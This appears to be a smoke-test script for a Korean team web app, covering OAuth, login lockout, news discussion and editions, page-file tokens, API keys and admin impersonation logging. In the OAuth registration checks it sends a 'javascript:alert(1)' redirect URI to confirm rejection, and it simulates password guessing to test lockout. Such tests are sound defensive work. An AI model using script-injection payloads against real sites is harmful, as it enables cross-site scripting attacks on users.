    const q = new URLSearchParams({ response_type: "code", client_id: cl.client_id, redirect_uri: "https://chatgpt.com/sec-cb", state: "s", code_challenge: "x".repeat(43), code_challenge_method: "S256" });
    const oa = await fetch(as.authorization_endpoint + "?" + q, { headers: { cookie: jar.n }, redirect: "manual" }), oh = await oa.text();
    ok(oa.status === 403 && oh.includes("잠겨") && !oh.includes('value="allow"'), `oauth: authorize needs the mcp feature (${oa.status})`);

    // 4) 로그인 잠금: IP A 에서 5번 틀리면 A 만 잠기고, IP B 의 맞는 비밀번호는 들어와요 (x-trio-strict: 로컬에서도 비밀번호 검사)
    execFileSync("node", ["scripts/add-user.mjs", ku, "잠금", "password1", "--team=swx2"], { stdio: "ignore" });
    const login = (ip, password) => call("k", "POST", "/auth/login", { username: ku, password }, { "x-trio-strict": "1", "cf-connecting-ip": ip });
    for (let i = 0; i < 5; i++) await login("203.0.113.9", "wrong-password");
    const lockedA = (await login("203.0.113.9", "password1")).status;
    const fromB = (await login("198.51.100.4", "password1")).status;
    const stillA = (await login("203.0.113.9", "password1")).status;
    ok(lockedA === 429 && fromB === 200 && stillA === 429, `auth: lockout is per (username, IP) — A locked ${lockedA} · correct login from B ${fromB} · A still locked ${stillA}`);
  } finally {
    d1(`DELETE FROM users WHERE username IN ('${mu}', '${nu}', '${ku}')`);
  }
});

// ---------- 뉴스 Signal Map: 지도 · 토론(2단) · 🤖 반박 · 반박 알림 (wrangler dev --var NEWS_FAKE_AI:1 이면 AI 없이) ----------
await section("news-map", async () => {
  const fid = "smk-f" + tag, iid = "smk-i" + tag, t0 = Date.now();
  d1(`INSERT INTO news_feeds (id, url, name, topic, created_at) VALUES ('${fid}', 'https://example.com/${fid}', 'Smoke Feed', 'china', ${t0})`);
  // 방금 나온 글로 — 지도의 '실시간'은 최근 40개라, 1시간 전 글은 로컬 DB 의 다른 새 글에 밀려 안 보였어요 (2026-11-20)
  d1(`INSERT INTO news_items (id, feed_id, url, title, published_at, raw, one_liner, geo, created_at) VALUES ('${iid}', '${fid}', 'https://example.com/${iid}', 'Beijing tightens rare earth smoke export', ${t0 - 1000}, 'China said on Monday it will tighten rare earth exports. Washington called the move coercive.', '중국이 희토류 수출을 죄어요', '["CN","US"]', ${t0})`);
  const uid2 = "smk-u" + tag;
  d1(`INSERT INTO news_items (id, feed_id, url, title, published_at, dated, raw, created_at) VALUES ('${uid2}', '${fid}', 'https://example.com/${uid2}', 'Undated smoke item', ${t0}, 0, 'x', ${t0})`);
  const yday = new Date(t0 + 9 * 3600e3 - 864e5).toISOString().slice(0, 10);
  const hadToday = d1(`SELECT day FROM news_briefs WHERE day = '${new Date(t0 + 9 * 3600e3).toISOString().slice(0, 10)}'`).length;
  d1(`INSERT OR IGNORE INTO news_briefs (day, headline, body, weights, item_count, created_at) VALUES ('${yday}', 'smoke brief', '', '[]', 0, ${t0})`);
  r = await call("a", "GET", "/news/map");
  ok(r.data.brief && r.data.brief.day && (hadToday || r.data.brief.day === yday), "news: map falls back to latest briefing with its date");
  ok(r.data.live.find((i) => i.id === uid2)?.dated === 0, "news: undated item flagged dated=0 (shown as 'new')");
  d1(`DELETE FROM news_items WHERE id = '${uid2}'`); if (!hadToday) d1(`DELETE FROM news_briefs WHERE day = '${yday}' AND headline = 'smoke brief'`);
  r = await call("a", "GET", "/news/map"); ok(r.status === 200 && Array.isArray(r.data.signals) && Array.isArray(r.data.threads) && typeof r.data.count === "number", "news: map shape");
  const sig = r.data.signals.find((s) => s.id === iid) || r.data.live.find((s) => s.id === iid);
  ok(sig && sig.geo.includes("CN") && Array.isArray(sig.readers), "news: map item has geo + readers");
  r = await call("a", "POST", `/news/item/${iid}/comments`, { body: "희토류는 협상 카드일 뿐이에요" }); ok(r.status === 200 && r.data.comment.stance === "memo" && r.data.notified.length === 0, "news: memo saved, nobody notified");
  const memo = r.data.comment;
  r = await call("b", "POST", `/news/item/${iid}/comments`, { body: "카드가 아니라 실제 공급 차단이에요", stance: "rebut", parent_id: memo.id });
  ok(r.status === 200 && r.data.comment.stance === "rebut" && r.data.notified.length === 1 && r.data.notified[0] === uidA, "news: friend's rebut notifies memo author (push trigger)");
  const reply = r.data.comment;
  r = await call("a", "POST", `/news/item/${iid}/comments`, { body: "3단?", stance: "agree", parent_id: reply.id }); ok(r.status === 400, "news: depth limit — no reply to a reply");
  r = await call("a", "POST", `/news/item/${iid}/comments`, { body: "내 메모에 내가 동의", stance: "agree", parent_id: memo.id }); ok(r.status === 200 && r.data.notified.length === 0, "news: own reply does not notify self");
  r = await call("a", "POST", `/news/item/${iid}/comments`, { body: "  " }); ok(r.status === 400, "news: empty comment 400");
  r = await call("b", "POST", `/news/comments/${memo.id}/ai-rebut`);
  ok(r.status === 200 && r.data.comment.ai === 1 && r.data.comment.stance === "rebut" && r.data.notified[0] === uidA, "news: AI rebut returned + notifies memo author");
  ok(d1(`SELECT ai, stance FROM news_comments WHERE parent_id = '${memo.id}' AND ai = 1`).length === 1, "news: AI rebut stored with ai=1 (D1)");
  ok(/^1\. .+\n> .+\n2\. /m.test(r.data.comment.body), "news: AI rebut = numbered counter-points, each with an evidence line");
  r = await call("b", "POST", `/news/comments/${memo.id}/ai-rebut`); ok(r.status === 409, "news: only one AI rebut per memo");
  r = await call("b", "POST", `/news/comments/${reply.id}/ai-rebut`); ok(r.status === 400, "news: AI rebut only on memos");
  r = await call("b", "PATCH", `/news/item/${iid}`, { read: true, flagged: true });
  r = await call("a", "GET", `/news/item/${iid}`);
  ok(r.status === 200 && r.data.comments.length === 4 && r.data.item.readers.includes(uidB) && r.data.item.stars.includes(uidB), "news: item has discussion + read/star marks of friends");
  r = await call("a", "GET", "/news/items?filter=all&balance=0&limit=200"); const li = r.data.items.find((i) => i.id === iid);
  ok(li && li.comments === 4 && li.disputed === true, "news: list shows 💬 count + ⚡ disputed");
  r = await call("a", "GET", "/news/inbox"); ok(r.status === 200 && r.data.n === 2 && r.data.last, "news: inbox has 2 replies from others");
  await call("a", "PUT", "/news/inbox/seen"); r = await call("a", "GET", "/news/inbox"); ok(r.data.n === 0, "news: inbox cleared after seen");
  r = await call("b", "DELETE", `/news/comments/${memo.id}`); ok(r.status === 404, "news: cannot delete others' memo");
  r = await call("a", "POST", "/news/threads", { title: "희토류 스모크", keywords: ["rare earth smoke"] }); ok(r.status === 200 && r.data.attached >= 1, "news: manual thread back-attaches by keyword");
  const th = r.data.id;
  r = await call("a", "GET", `/news/thread/${th}`); ok(r.status === 200 && r.data.items.some((i) => i.id === iid), "news: thread timeline lists item");
  r = await call("a", "POST", `/news/thread/${th}/story`); ok(r.status === 200 && typeof r.data.story === "string" && r.data.story.length > 0, "news: story so far generated");
  r = await call("a", "DELETE", `/news/comments/${memo.id}`); ok(r.status === 200, "news: delete own memo");
  ok(d1(`SELECT COUNT(*) AS n FROM news_comments WHERE item_id = '${iid}'`)[0].n === 0, "news: replies go with the memo");
  d1(`DELETE FROM news_threads WHERE id = '${th}'`); d1(`DELETE FROM news_items WHERE id = '${iid}'`); d1(`DELETE FROM news_feeds WHERE id = '${fid}'`);
});

// ---------- 뉴스 신문(하루 한 부) · 되채우기 · 크론 예산 (wrangler dev --var NEWS_FAKE_AI:1) ----------
await section("news-edition", async () => {
  const { sectionOf, kstDay } = await import("../src/news.js");
  ok(sectionOf("semi") === "tech" && sectionOf("macro") === "economy" && sectionOf("energy") === "economy" && sectionOf("china") === "geopolitics" && sectionOf("europe") === "geopolitics" && sectionOf("ai") === "ai" && sectionOf("china", "ai") === "ai" && sectionOf("ai", "bogus") === "ai", "edition: topic → section map (AI tag overrides)");
  ok(kstDay(Date.parse("2026-10-12T15:30:00Z")) === "2026-10-13" && kstDay(Date.parse("2026-10-12T14:59:00Z")) === "2026-10-12", "edition: item day = KST date");
  // 예산 포장: 한도를 넘는 fetch 는 막혀요 (Node 에서 같은 모듈)
  const { withBudget, BudgetError } = await import("../src/lib/budget.js");
  let blocked = null;
  const rb = await withBudget(3, async () => { for (let i = 0; i < 5; i++) { try { await fetch(BASE + "/"); } catch (e) { blocked = e; break; } } });
  ok(rb.used === 3 && blocked instanceof BudgetError, "budget: 4th fetch over a limit of 3 is refused");

  // 지난 실행이 중간에 멈추며 남긴 '임시 마감'(smk-hold)부터 지워요 — 남아 있으면 그날이 영영 마감된 걸로 보여 엉뚱한 날을 골랐어요 (2026-11-20)
  d1(`DELETE FROM news_editions WHERE headline = 'smk-hold'`);
  // 로컬 DB 에는 그날그날 받아 둔 진짜 뉴스가 있을 수 있어요 → 아래 검사는 우리가 넣은 smk- 글만 세요 (2026-11-20: 9/20–10/11 매일 진짜 글이 있어 글 수가 달라 실패했어요)
  const t0 = Date.now(), D = kstDay(t0 - 58 * 864e5), DT = Date.parse(D + "T03:00:00Z"); // 그날 정오(한국)
  const mine = (list) => (list || []).filter((x) => String(x?.id ?? x?.item?.id ?? "").startsWith("smk-")).length;
  // 지난 실행이 남긴 smk- 줄 · 그날 신문부터 지워요
  d1(`DELETE FROM news_editions WHERE day IN (SELECT DISTINCT day FROM news_items WHERE id LIKE 'smk-%')`);
  d1(`DELETE FROM news_items WHERE id LIKE 'smk-%'`); d1(`DELETE FROM news_feeds WHERE id LIKE 'smk-f%'`); d1(`DELETE FROM news_jobs WHERE name = 'backfill'`);
  const fs = "smk-fs" + tag, fa = "smk-fa" + tag;
  d1(`INSERT INTO news_feeds (id, url, name, topic, created_at) VALUES ('${fs}', 'http://127.0.0.1:1/${fs}', 'Smoke Semi', 'semi', ${t0}), ('${fa}', 'http://127.0.0.1:1/${fa}', 'Smoke AI', 'ai', ${t0})`);
  const ids = [0, 1, 2, 3, 4].map((n) => `smk-e${n}${tag}`);
  d1(`INSERT INTO news_items (id, feed_id, url, title, published_at, raw, created_at, day, section) VALUES ` + ids.map((id, n) =>
    `('${id}', '${n < 3 ? fs : fa}', 'https://example.com/${id}', 'Smoke edition story ${n} TSMC Taiwan', ${DT + n * 60e3}, 'TSMC in Taiwan said story ${n}.', ${t0}, '${D}', '${n < 3 ? "tech" : "ai"}')`).join(","));
  // 되채우기: 가장 오래된 날(D)부터 — 요약 → 마감 신문
  // AI 가 계속 답을 안 주는 글(가짜 AI: 제목에 NOANSWER) → 두 번째에 건너뛰기, 그날은 3걸음 규칙 없이 마감
  const D0 = kstDay(t0 - 59 * 864e5), nx = "smk-nx" + tag;
  // 지난 실행이 남긴 smk- 줄 · 그날 신문을 먼저 지우고, D0 보다 오래된 날(60일 창 안)에 남은 '마감 안 된' 다른 글은 잠깐 마감 자리로 막아요
  // (되채우기는 가장 오래된 날부터 고르니, 남은 줄이 있으면 우리 날 대신 그날을 골라서 실패했어요 — 2026-10-26)
  const blockDays = d1(`SELECT DISTINCT i.day, e.status FROM news_items i LEFT JOIN news_editions e ON e.day = i.day WHERE i.day >= '${kstDay(t0 - 60 * 864e5)}' AND i.day < '${D0}' AND (e.day IS NULL OR e.status <> 'closed')`);
  const holdNew = blockDays.filter((x) => !x.status).map((x) => x.day), holdDraft = blockDays.filter((x) => x.status).map((x) => x.day);
  const inList = (a) => a.map((d) => `'${d}'`).join(",");
  if (holdNew.length) d1(`INSERT INTO news_editions (day, headline, status, item_count, built_at) VALUES ${holdNew.map((d) => `('${d}', 'smk-hold', 'closed', 0, 0)`).join(",")}`);
  if (holdDraft.length) d1(`UPDATE news_editions SET status = 'closed' WHERE day IN (${inList(holdDraft)})`);
  d1(`INSERT INTO news_items (id, feed_id, url, title, published_at, raw, created_at, day, section) VALUES ('${nx}', '${fa}', 'https://example.com/${nx}', 'NOANSWER smoke', ${Date.parse(D0 + "T03:00:00Z")}, 'x', ${t0}, '${D0}', 'ai')`);
  r = await call("a", "POST", "/news/backfill"); ok(r.data.day === D0 && r.data.built === false && r.data.todo >= 1 && (r.data.failed || []).some((f) => /NOANSWER/.test(f)), "backfill: no answer once → retried later");
  r = await call("a", "POST", "/news/backfill"); ok(r.data.day === D0 && r.data.built === true && r.data.stuck < 3, "backfill: no answer twice → item skipped, day closes normally");
  ok(d1(`SELECT sum_skip, summary FROM news_items WHERE id = '${nx}'`)[0].sum_skip === 1, "backfill: skipped item flagged sum_skip=1, summary null (D1)");
  r = await call("a", "POST", "/news/backfill");
  ok(r.status === 200 && r.data.day === D && r.data.summed >= 5 && r.data.built === true && r.data.subrequests <= 40, "backfill: step summarizes the oldest day and closes its edition");
  ok(d1(`SELECT COUNT(*) AS n FROM news_items WHERE day = '${D}' AND id LIKE 'smk-%' AND summary IS NOT NULL AND one_liner IS NOT NULL`)[0].n === 5, "backfill: summary + one_liner stored (D1)");
  const built1 = d1(`SELECT built_at, status FROM news_editions WHERE day = '${D}'`)[0];
  ok(built1?.status === "closed", "backfill: edition row closed (D1)");
  r = await call("a", "POST", "/news/backfill");
  ok(r.status === 200 && r.data.day !== D && d1(`SELECT built_at FROM news_editions WHERE day = '${D}'`)[0].built_at === built1.built_at, "backfill: idempotent — closed day is not rebuilt");
  r = await call("a", "GET", `/news/edition/${D}`);
  const E = r.data;
  ok(r.status === 200 && E.status === "closed" && E.headline && E.front.length >= 3 && E.front.length <= 5 && E.front.every((f) => f.item.summary && typeof f.why === "string"), "edition: front 3–5 with summaries");
  ok(mine(E.sections.tech) === 3 && mine(E.sections.ai) === 2 && mine(E.sections.geopolitics) === 0 && mine(E.sections.economy) === 0 && Array.isArray(E.late) && E.count >= 5, "edition: sections from feed topics");
  ok(E.sections.tech[0].readers && typeof E.sections.tech[0].comments === "number" && E.sections.tech[0].summary, "edition: items carry summary + readers + comments");
  r = await call("a", "GET", `/news/editions?from=${kstDay(t0 - 60 * 864e5)}&to=${kstDay(t0)}`);
  const L = r.data.editions.find((e) => e.day === D);
  ok(r.status === 200 && L && L.counts.tech >= 3 && L.counts.ai >= 2 && L.items >= 5 && L.status === "closed", "editions: list with counts");
  r = await call("a", "GET", "/news/edition/2026-13-99x"); ok(r.status === 400, "edition: bad day 400");
  r = await call("a", "GET", "/news/edition/today"); ok(r.status === 200 && ["live", "draft", "closed"].includes(r.data.status), "edition: today works (live before any build)");

  // 크론 예산: 피드 14곳(전부 실패하는 주소) + 요약 안 된 글 30편이 있어도 크론마다 바깥 요청 40개 안
  const many = Array.from({ length: 14 }, (_, n) => `('smk-fm${n}${tag}', 'http://127.0.0.1:1/m${n}${tag}', 'Smoke M${n}', 'macro', ${t0})`);
  d1(`INSERT INTO news_feeds (id, url, name, topic, created_at) VALUES ${many.join(",")}`);
  d1(`INSERT INTO news_items (id, feed_id, url, title, published_at, raw, created_at, day, section) VALUES ` + Array.from({ length: 30 }, (_, n) =>
    `('smk-c${n}${tag}', '${fa}', 'https://example.com/c${n}${tag}', 'Smoke cron story ${n}', ${t0 - n * 60e3}, 'x', ${t0}, '${kstDay(t0 - n * 60e3)}', 'ai')`).join(","));
  for (const c of ["hourly", "am", "close"]) {
    r = await call("a", "POST", `/cron/run?cron=${c}`);
    ok(r.status === 200 && r.data.limit === 40 && r.data.used > 0 && r.data.used <= 40, `cron ${c}: ${r.data?.used} subrequests ≤ 40`);
  }
  ok(d1(`SELECT status FROM news_editions WHERE day = '${kstDay(Date.now())}'`)[0]?.status === "closed", "cron close: today's edition closed");
  r = await call("a", "POST", "/cron/run?cron=am"); ok(d1(`SELECT status FROM news_editions WHERE day = '${kstDay(Date.now())}'`)[0]?.status === "closed", "cron am: draft never reopens a closed edition");
  d1(`DELETE FROM news_items WHERE id LIKE 'smk-%${tag}'`); d1(`DELETE FROM news_feeds WHERE id LIKE 'smk-f%${tag}'`);
  d1(`DELETE FROM news_editions WHERE day = '${D}' OR day = '${D0}' OR day = '${kstDay(Date.now())}'`); d1(`DELETE FROM news_jobs`);
  d1(`DELETE FROM news_editions WHERE headline = 'smk-hold'`);
  if (holdDraft.length) d1(`UPDATE news_editions SET status = 'draft' WHERE day IN (${inList(holdDraft)})`);
});

// ---------- 페이지 파일: sandbox iframe 은 쿠키가 없어서 /pf/<id>/~<토큰>/ 으로 불러요 ----------
await section("page-files", async () => {
  const files = { "index.html": '<!doctype html><html><head><link rel="stylesheet" href="style.css"></head><body>hi</body></html>', "style.css": "body{color:red}" };
  const pa = (await call("a", "POST", "/pages", { title: "파일 토큰", files })).data.page;
  const pa2 = (await call("a", "POST", "/pages", { title: "다른 페이지", files })).data.page;
  const raw = (path, cookie) => fetch(BASE + path, { headers: cookie ? { cookie } : {} });
  r = await raw(`/pf/${pa.id}/style.css`); ok(r.status === 401, "pf: no cookie, no token → 401 (what a sandbox iframe used to get)");
  r = await raw(`/pf/${pa.id}/style.css`, jar.a); ok(r.status === 200, "pf: cookie still works");
  const t = await call("a", "GET", `/pages/${pa.id}/file-token`); ok(t.status === 200 && t.data.token, "pf: file token issued to owner");
  r = await raw(`/pf/${pa.id}/~${t.data.token}/style.css`); ok(r.status === 200 && (await r.text()).includes("red"), "pf: token loads style.css without cookie");
  r = await raw(`/pf/${pa.id}/~${t.data.token}/index.html`); ok(r.status === 200 && (await r.text()).includes("/js/page-bridge.js"), "pf: token loads index.html with bridge");
  r = await raw(`/pf/${pa2.id}/~${t.data.token}/style.css`); ok(r.status === 401, "pf: token is bound to one page");
  r = await raw(`/pf/${pa.id}/~${t.data.token.slice(0, -2)}xx/style.css`); ok(r.status === 401, "pf: tampered token → 401");
  r = await call("b", "GET", `/pages/${pa.id}/file-token`); ok(r.status === 404, "pf: no token for someone else's private page");
  await call("a", "DELETE", `/pages/${pa.id}`); await call("a", "DELETE", `/pages/${pa2.id}`);
});

// ---------- 개인 API 키 + /api/v1 (바깥 사이트, 키만 · CORS *) ----------
await section("apikeys", async () => {
  const v1 = (path, h = {}, method = "GET") => fetch(BASE + "/api/v1" + path, { method, headers: h });
  const today = new Date(Date.now() + 9 * 3600e3).toISOString().slice(0, 10);
  const plan = (await call("a", "POST", "/plans", { scope: "day", period: "D:" + today, text: "v1 계획 " + tag })).data.plan;
  const k = await call("a", "POST", "/apikeys", { name: "smoke" });
  ok(k.status === 201 && /^swx2_/.test(k.data.secret) && k.data.key.prefix === k.data.secret.slice(0, 10), "apikey: created, secret shown once");
  const H = { authorization: "Bearer " + k.data.secret };
  r = await v1("/plans/today", H); let d = await r.json();
  ok(r.status === 200 && d.date === today && d.plans.some((p) => p.id === plan.id && p.text === plan.text), "v1: plans/today with key returns my plan");
  ok(r.headers.get("access-control-allow-origin") === "*", "v1: CORS * on GET");
  r = await v1(`/plans?from=${today}&to=${today}`, H); d = await r.json(); ok(r.status === 200 && d.plans.some((p) => p.id === plan.id), "v1: plans range");
  r = await v1("/plans?from=2026-01-01&to=2026-06-01", H); ok(r.status === 400, "v1: range over 62 days 400");
  r = await v1("/me", H); d = await r.json(); ok(r.status === 200 && d.user.id && !("role" in d.user), "v1: me");
  r = await v1("/plans/today"); ok(r.status === 401, "v1: no key 401");
  r = await v1("/plans/today", { cookie: jar.a }); ok(r.status === 401, "v1: cookie only 401");
  r = await v1("/plans/today", { origin: "https://example.com", "access-control-request-method": "GET", "access-control-request-headers": "authorization" }, "OPTIONS");
  ok(r.status === 204 && r.headers.get("access-control-allow-origin") === "*" && /authorization/i.test(r.headers.get("access-control-allow-headers") || ""), "v1: CORS preflight");
  r = await v1("/plans/today", H, "POST"); ok(r.status === 405, "v1: write method 405");
  r = await fetch(BASE + "/api/plans?periods=D:" + today, { headers: H }); ok(r.status === 401, "apikey: can't call /api/plans");
  r = await fetch(BASE + "/api/notes", { headers: H }); ok(r.status === 401, "apikey: can't call /api/notes");
  r = await call("b", "DELETE", "/apikeys/" + k.data.key.id); ok(r.status === 404, "apikey: others can't revoke my key");
  const meId = (await call("a", "GET", "/me")).data.user.id;
  d1(`UPDATE users SET state = 'suspended' WHERE id = '${meId}'`);
  r = await v1("/plans/today", H); ok(r.status === 401, "v1: suspended user 401");
  d1(`UPDATE users SET state = 'active' WHERE id = '${meId}'`);
  r = await call("a", "GET", "/apikeys"); ok(r.status === 200 && r.data.keys.length === 1 && !("key_hash" in r.data.keys[0]) && r.data.keys[0].last_used_at, "apikey: list (no hash, last used)");
  for (let i = 0; i < 4; i++) await call("a", "POST", "/apikeys", { name: "more" + i });
  r = await call("a", "POST", "/apikeys", { name: "sixth" }); ok(r.status === 400, "apikey: max 5 per user");
  for (const x of (await call("a", "GET", "/apikeys")).data.keys) await call("a", "DELETE", "/apikeys/" + x.id);
  r = await v1("/plans/today", H); ok(r.status === 401, "v1: revoked key 401");
  await call("a", "DELETE", "/plans/" + plan.id);
});

// ---------- 서버 정리: 프로필 사진 캐시 · OAuth 등록 제한 · 대신 들어가기 기록 ----------
await section("hygiene", async () => {
  const W = "t_w" + tag, N = "t_n" + tag, IMPA = "t_v" + tag;
  mk(W, "사진주인", "password1"); mk(IMPA, "관리V", "password1");
  execFileSync("node", ["scripts/add-user.mjs", N, "남", "password1"], { stdio: "ignore" }); // 팀 없음 → 남
  d1(`UPDATE users SET role = 'admin' WHERE username = '${IMPA}'`);
  const t0 = Date.now(), wId = d1(`SELECT id FROM users WHERE username = '${W}'`)[0].id;
  const raw = async (who, path, headers = {}) => fetch(BASE + path, { headers: { cookie: jar[who] || "", ...headers } });
  const reg = (body, ip) => fetch(BASE + "/oauth/register", { method: "POST", headers: { "content-type": "application/json", ...(ip ? { "cf-connecting-ip": ip } : {}) }, body: JSON.stringify(body) });
  const CB = ["https://hyg.example/cb"];
  // 세 부분이 서로 막지 않게: 한 부분이 던지면 FAIL 하나로 적고 다음으로
  const part = async (name, fn) => { try { await fn(); } catch (e) { ok(false, `${name}: threw ${e?.message || e}`); } };
  try {
    for (const [k, u] of [["w", W], ["n", N], ["v", IMPA]]) await call(k, "POST", "/auth/login", { username: u, password: "password1" });
    await part("avatar", async () => {
    // 1) 프로필 사진: 목록에는 주소만 · 그 주소는 1년 캐시(immutable) + ETag · 304 · 남은 404
    const bytes = Buffer.from("\x89PNG hygiene " + tag), PIC = "data:image/png;base64," + bytes.toString("base64");
    r = await call("w", "PATCH", "/me", { avatar: PIC }); const url = r.data?.user?.avatar || "";
    r = await call("a", "GET", "/users"); const listed = r.data?.users?.find((u) => u.id === wId);
    ok(listed && listed.avatar === url && !JSON.stringify(r.data).includes("data:image"), `avatar: /users carries a URL, not the photo bytes (${String(listed?.avatar).slice(0, 40)})`);
    r = await call("w", "GET", "/me"); ok(r.data.user.avatar === url && /^\/api\/avatar\//.test(url), "avatar: /me carries the same versioned URL");
    let res = await raw("a", url); const got = Buffer.from(await res.arrayBuffer()), cc = res.headers.get("cache-control") || "", etag = res.headers.get("etag");
    ok(res.status === 200 && res.headers.get("content-type") === "image/png" && got.equals(bytes), `avatar: URL serves the image bytes (${res.status})`);
    ok(/immutable/.test(cc) && /max-age=31536000/.test(cc) && /private/.test(cc) && !!etag, `avatar: versioned URL is cached for a year, private (${cc})`);
    res = await raw("a", url, { "if-none-match": etag }); ok(res.status === 304, `avatar: same ETag → 304 (${res.status})`);
    res = await raw("a", url.replace(/\?v=.*/, "?v=old")); ok(res.status === 200 && /no-cache/.test(res.headers.get("cache-control") || ""), "avatar: old version URL is not cached long");
    res = await raw("n", url); ok(res.status === 404, `avatar: someone outside the team can't load it (${res.status})`);
    res = await raw("x", url); ok(res.status === 401, `avatar: logged-out request → 401 (${res.status})`);
    r = await call("w", "PATCH", "/me", { avatar: "data:image/png;base64," + Buffer.from("other " + tag).toString("base64") });
    ok(r.data?.user?.avatar && r.data.user.avatar !== url, "avatar: a new photo gets a new URL (old cache can't stick)");
    });
    await part("oauth register", async () => {
    // 2) OAuth 등록 제한: 주소 길이 · 개수 · IP 당 시간 제한 · 전체 개수 · 안 쓰인 클라이언트 정리
    let res = await reg({ client_name: "hyg", redirect_uris: ["https://hyg.example/" + "a".repeat(600)] }); ok(res.status === 400, `oauth register: redirect URI over 512 chars → 400 (${res.status})`);
    res = await reg({ client_name: "hyg", redirect_uris: Array.from({ length: 6 }, (_, i) => `https://hyg.example/cb${i}`) }); ok(res.status === 400, `oauth register: more than 5 redirect URIs → 400 (${res.status})`);
    res = await reg({ client_name: "hyg", redirect_uris: ["javascript:alert(1)"] }); ok(res.status === 400, "oauth register: non-http redirect → 400");
    const ip = `203.0.113.${1 + (Number.parseInt(tag, 36) % 250)}`; let hit = 0, n = 0;
    for (; n < 12; n++) { res = await reg({ client_name: "hyg", redirect_uris: CB }, ip); if (res.status === 429) { hit = n + 1; break; } }
    ok(hit === 11, `oauth register: the same IP is stopped after 10 in an hour (429 on try ${hit || "never"})`);
    res = await reg({ client_name: "hyg", redirect_uris: CB }, "198.51.100.9"); ok(res.status === 201, `oauth register: another IP still works (${res.status})`);
    const total = d1("SELECT COUNT(*) AS n FROM oauth_clients")[0].n, fill = Math.max(0, 500 - total);
    if (fill) d1(`WITH RECURSIVE k(i) AS (SELECT 1 UNION ALL SELECT i + 1 FROM k WHERE i < ${fill}) INSERT INTO oauth_clients (client_id, client_name, redirect_uris, created_at) SELECT 'c_hygfill${tag}_' || i, 'hyg', '[]', ${t0} FROM k`);
    res = await reg({ client_name: "hyg", redirect_uris: CB }, "198.51.100.10"); ok(res.status === 503, `oauth register: full (500 clients) → 503 (${res.status})`);
    d1(`DELETE FROM oauth_clients WHERE client_id LIKE 'c_hygfill${tag}_%'`);
    const old = t0 - 10 * 864e5, aId = d1(`SELECT id FROM users WHERE username = '${W}'`)[0].id;
    d1(`INSERT INTO oauth_clients (client_id, client_name, redirect_uris, created_at) VALUES ('c_hygstale${tag}', 'hyg', '[]', ${old}), ('c_hygused${tag}', 'hyg', '[]', ${old}), ('c_hygfresh${tag}', 'hyg', '[]', ${t0});
        INSERT INTO oauth_tokens (access_hash, refresh_hash, client_id, user_id, scope, access_expires, refresh_expires, created_at) VALUES ('hygacc${tag}', 'hygref${tag}', 'c_hygused${tag}', '${aId}', 'mcp', ${t0}, ${t0 + 864e5}, ${old})`);
    r = await call("w", "POST", "/cron/run?cron=purge");
    const left = d1(`SELECT client_id FROM oauth_clients WHERE client_id IN ('c_hygstale${tag}', 'c_hygused${tag}', 'c_hygfresh${tag}')`).map((x) => x.client_id).sort();
    ok(r.status === 200 && left.join() === [`c_hygfresh${tag}`, `c_hygused${tag}`].sort().join(), `oauth cleanup: daily purge drops a 10-day-old client that never got a token, keeps used + new ones (${r.status} · ${left.length} left)`);
    });
    await part("impersonation log", async () => {
    // 3) 대신 들어가기 기록: 시작 · 끝(돌아가기 · 로그아웃) · 누가 · 누구로 · IP 해시 · 관리자만
    const vId = d1(`SELECT id FROM users WHERE username = '${IMPA}'`)[0].id, nId = d1(`SELECT id FROM users WHERE username = '${N}'`)[0].id;
    await call("vi", "POST", "/auth/login", { username: IMPA, password: "password1" });
    r = await call("vi", "POST", `/admin/users/${nId}/impersonate`); ok(r.status === 200, "impersonation: admin goes in as a member");
    r = await call("vi", "POST", "/auth/unimpersonate"); ok(r.status === 200, "impersonation: back to admin");
    await call("vi", "POST", `/admin/users/${nId}/impersonate`); await call("vi", "POST", "/auth/logout");
    r = await call("v", "GET", "/admin/impersonations");
    const mine = (r.data?.log || []).filter((e) => e.admin.id === vId && e.user.id === nId);
    ok(r.status === 200 && mine.filter((e) => e.kind === "start").length === 2 && mine.filter((e) => e.kind === "end").length === 2, `impersonation log: 2 starts + 2 ends (unimpersonate · logout) recorded (${r.status} · ${mine.map((e) => e.kind).join(",")})`);
    ok(mine.length === 4 && mine.every((e) => e.admin.username === IMPA && e.user.username === N && /^[0-9a-f]{12}$/.test(e.ip) && e.at >= t0), "impersonation log: who · whom · when · IP hash (not the raw IP)");
    ok(mine[0]?.kind === "end" && mine[0].at >= mine[mine.length - 1].at, "impersonation log: newest first");
    r = await call("n", "GET", "/admin/impersonations"); ok(r.status === 403, "impersonation log: members can't read it");
    r = await call("n", "GET", "/apps/imp_log/state"); ok(r.status === 404, "impersonation log: not reachable through the /apps store");
    });
  } finally {
    await call("w", "PATCH", "/me", { avatar: null });
    d1(`DELETE FROM oauth_clients WHERE client_name = 'hyg' AND (created_at >= ${t0} OR client_id LIKE 'c_hyg%')`);
    d1(`DELETE FROM oauth_tokens WHERE access_hash = 'hygacc${tag}'`);
  }
});

// 개인 자료 공급사 (서버 없이 — fetch 를 잠깐 가짜로 바꿔서 확인해요)
{ const { privacyChecks } = await import("./privacy-check.mjs"); await privacyChecks(ok); }

r = await call("a", "POST", "/auth/logout"); r = await call("a", "GET", "/me"); ok(r.status === 401, "logout");

// 끝날 때: 이 실행이 만든 임시 계정만 (test.mjs 로 여럿이 같이 돌 때 남의 것을 지우지 않게). 혼자 돌면 예전처럼 t_… 전부
execFileSync("node", ["scripts/test-cleanup.mjs", ...(process.env.TEST_RUN ? ["--tag=" + tag] : [])], { stdio: "ignore" });
console.log("cleaned up test users");
writeSummary({ script: "smoke" });
